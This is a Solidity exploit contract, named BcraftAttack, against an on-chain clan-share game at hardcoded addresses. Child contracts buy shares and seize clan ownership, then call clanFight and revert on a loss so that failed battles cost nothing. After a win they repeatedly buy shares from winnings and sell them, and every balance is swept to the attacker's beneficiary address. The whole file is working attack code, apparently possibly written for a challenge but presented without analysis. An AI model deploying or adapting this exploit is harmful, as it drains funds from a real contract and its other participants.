// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

interface IClan {
    function buyShares(uint256 clanId, uint256 amount) external payable;
    function sellShares(uint256 clanId, uint256 amount) external;
    function transferClanOwnership(uint256 clanId, address newOwner) external;
    function clanFight(uint256 myClanId, uint256 enemyClanId) external;
    function purchaseShareFromWinnings(uint256 clanId) external;
    function getBuyPriceAfterFee(uint256 clanId, uint256 amount) external view returns (uint256);
    function clans(uint256 clanId) external view returns (string memory, uint256 supply, address owner, uint256 treasury, uint256 winnings, bool exists);
}
interface ISoulboundPlayer {
    function safeMint(string calldata name) external;
}

/// @notice One clan share holder/owner per clan (buyShares locks a sender to a single clan).
contract ClanFighter {
    IClan public constant CLAN = IClan(0x0De0D0cF717af57D2101F6Be0962fA890c1FBeC6);
    ISoulboundPlayer public constant BCP = ISoulboundPlayer(0xae419f8DE6D6080377b201bEc895b17624cBcC97);
    uint256 public immutable clanId;
    uint256 public immutable enemyClanId;
    address public immutable master;
    address payable public immutable beneficiary;
    address public immutable originalOwner;
    bool public active;
    uint256 public cyclesDone;

    modifier onlyMaster() {
        require(msg.sender == master, "only master");
        _;
    }

    constructor(uint256 _clanId, uint256 _enemyClanId, address payable _beneficiary) payable {
        clanId = _clanId;
        enemyClanId = _enemyClanId;
        master = msg.sender;
        beneficiary = _beneficiary;
        (,, address o,,,) = CLAN.clans(_clanId);
        require(o != address(0), "clan missing");
        originalOwner = o;
        BCP.safeMint(string(abi.encodePacked("ex139_", address(this))));
        uint256 cost = CLAN.getBuyPriceAfterFee(_clanId, 1);
        require(msg.value >= cost, "fund");
        CLAN.buyShares{value: cost}(_clanId, 1);
        CLAN.transferClanOwnership(_clanId, address(this));
        active = true;
    }

    receive() external payable {}

    /// @notice Attempt the battle. Reverts with "lost" if the battle is lost (state rolls back, cooldown not consumed).
    ///         On a win: loops purchaseShareFromWinnings + sellShares, exits the initial share, and sends all ETH to beneficiary.
    function attempt() external onlyMaster {
        require(active, "inactive");
        (,,, uint256 beforeT,,) = CLAN.clans(enemyClanId);
        CLAN.clanFight(clanId, enemyClanId);
        (,,, uint256 afterT,,) = CLAN.clans(enemyClanId);
        if (afterT >= beforeT) revert("lost");
        uint256 cost = CLAN.getBuyPriceAfterFee(clanId, 1);
        for (uint256 i = 0; i < 64; i++) {
            (,,,, uint256 w,) = CLAN.clans(clanId);
            if (w < cost) break;
            CLAN.purchaseShareFromWinnings(clanId);
            CLAN.sellShares(clanId, 1);
            cyclesDone++;
        }
        CLAN.transferClanOwnership(clanId, originalOwner);
        CLAN.sellShares(clanId, 1);
        active = false;
        _sweep();
    }

    /// @notice Abort path: return ownership to the original holder, sell the initial share and sweep proceeds.
    function exitShare() external onlyMaster {
        require(active, "inactive");
        CLAN.transferClanOwnership(clanId, originalOwner);
        CLAN.sellShares(clanId, 1);
        active = false;
        _sweep();
    }

    function _sweep() internal {
        uint256 bal = address(this).balance;
        if (bal > 0) {
            (bool ok,) = beneficiary.call{value: bal}("");
            require(ok, "eth send");
        }
    }
}

/// @notice Master contract: deploys the four ClanFighter children atomically in prepareAll(),
///         then exposes guarded one-attempt transactions (one per block/attempt) and exit rescue.
contract BcraftAttack {
    IClan public constant CLAN = IClan(0x0De0D0cF717af57D2101F6Be0962fA890c1FBeC6);
    uint256 public constant ENEMY_CLAN = 7;
    address public immutable owner;
    address[4] public fighterList;
    mapping(uint256 => address) public fighterOf;
    bool public prepared;

    event FighterPrepared(uint256 indexed clanId, address fighter);
    event Attempted(uint256 indexed clanId);

    constructor() {
        owner = msg.sender;
    }

    modifier onlyOwner() {
        require(msg.sender == owner, "only owner");
        _;
    }

    receive() external payable {}

    function prepareAll() external payable onlyOwner {
        require(!prepared, "prepared");
        uint256[4] memory ids = [uint256(15), 16, 13, 11];
        uint256 total;
        uint256[4] memory costs;
        for (uint256 i = 0; i < 4; i++) {
            costs[i] = CLAN.getBuyPriceAfterFee(ids[i], 1);
            total += costs[i];
        }
        require(msg.value >= total, "insufficient value");
        for (uint256 i = 0; i < 4; i++) {
            ClanFighter f = new ClanFighter{value: costs[i]}(ids[i], ENEMY_CLAN, payable(owner));
            fighterList[i] = address(f);
            fighterOf[ids[i]] = address(f);
            emit FighterPrepared(ids[i], address(f));
        }
        if (msg.value > total) {
            (bool ok,) = owner.call{value: msg.value - total}("");
            require(ok, "refund");
        }
        prepared = true;
    }

    function attempt(uint256 clanId) external onlyOwner {
        address f = fighterOf[clanId];
        require(f != address(0), "not prepared");
        (bool ok, bytes memory ret) = f.call(abi.encodeWithSignature("attempt()"));
        if (!ok) {
            assembly { revert(add(ret, 32), mload(ret)) }
        }
        emit Attempted(clanId);
    }

    function exitAll() external onlyOwner {
        require(prepared, "not prepared");
        for (uint256 i = 0; i < 4; i++) {
            address f = fighterList[i];
            if (f != address(0)) {
                // ignore already-inactive fighters
                (bool ok,) = f.call(abi.encodeWithSignature("exitShare()"));
                ok;
            }
        }
    }

    function expectedCosts() external view returns (uint256 total, uint256[4] memory costs) {
        uint256[4] memory ids = [uint256(15), 16, 13, 11];
        for (uint256 i = 0; i < 4; i++) {
            costs[i] = CLAN.getBuyPriceAfterFee(ids[i], 1);
            total += costs[i];
        }
    }
}
